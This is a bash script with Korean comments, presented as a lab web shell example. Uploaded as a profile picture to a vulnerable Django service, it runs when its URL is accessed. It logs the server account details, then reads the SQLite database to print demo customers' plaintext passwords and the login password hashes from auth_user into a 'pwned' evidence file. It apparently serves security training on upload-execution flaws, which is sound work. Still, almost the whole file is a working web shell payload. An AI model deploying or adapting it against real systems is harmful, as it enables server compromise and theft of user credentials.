#!/usr/bin/env bash
# [실습 웹쉘 예시 - .sh] 프로필 사진으로 업로드한 뒤, 업로드 실행 서비스의
# URL(http://localhost:8000/media/avatars/webshell.sh)에 '접근'하면 Django 가 이 스크립트를 '실행'한다.
#
# 수행 내용(외부 연결/리버스 셸 없음):
#   1) 실행 계정/환경을 증거 파일로 남긴다 (서버 측 실행 증명).
#   2) 장고 내장 SQLite 파일(db.sqlite3)을 직접 읽어 '유출 범위'를 확인한다.
#      SQLite 는 계정/권한이 없어 파일을 읽으면 DB 전체가 열린다:
#      - demo_records 테이블: 가상 고객 + '평문 비밀번호'
#      - auth_user   테이블 : 로그인 '해시'까지 함께 노출(범위 제한 없음)
# 증거 디렉터리: 실행 서비스의 문서 루트(LAB_EXEC_DOCROOT) 하위 _evidence.
# 실행 서비스는 cwd 를 문서 루트로 두고 스크립트를 실행하므로 $PWD 도 동일하다.
EV="${LAB_EXEC_DOCROOT:-$(pwd)}/_evidence"
mkdir -p "$EV"
TS=$(date +%Y%m%d_%H%M%S)
OUT="$EV/pwned_${TS}.txt"

{
  echo "=== 서버 측 실행 증거 (server-side execution evidence) ==="
  echo "time    : $(date -Is 2>/dev/null || date)"
  echo "whoami  : $(whoami)"
  echo "id      : $(id 2>/dev/null)"
  echo "hostname: $(hostname)"
  echo "pwd     : $(pwd)"
  echo
  echo "=== DB 유출 범위 (SQLite 파일: ${LAB_LEAK_DB_NAME}) ==="
  echo "SQLite 는 계정/권한이 없다 → 파일을 읽을 수 있으면 DB 전체가 열린다."
  DB="${LAB_LEAK_DB_NAME}"
  echo "[demo_records_democustomer] 가상 고객 + 평문 비밀번호 (전부 읽힘):"
  python3 - "$DB" <<'PY' 2>&1
import sqlite3, sys
c = sqlite3.connect("file:%s?mode=ro" % sys.argv[1], uri=True)
cur = c.cursor()
cur.execute("SELECT count(*) FROM demo_records_democustomer")
print("rows =", cur.fetchone()[0])
for r in cur.execute("SELECT name, email, lab_plaintext_password FROM demo_records_democustomer LIMIT 3"):
    print("  ", r[0], "/", r[1], "/ pw=", r[2])
c.close()
PY
  echo
  echo "[auth_user] 로그인 해시까지 함께 노출 (범위 제한 없음):"
  python3 - "$DB" <<'PY' 2>&1
import sqlite3, sys
c = sqlite3.connect("file:%s?mode=ro" % sys.argv[1], uri=True)
for r in c.execute("SELECT username, password FROM auth_user LIMIT 3"):
    print("  ", r[0], "/", r[1])
c.close()
PY
} | tee "$OUT"

echo
echo "[+] 증거 파일 생성: $OUT"
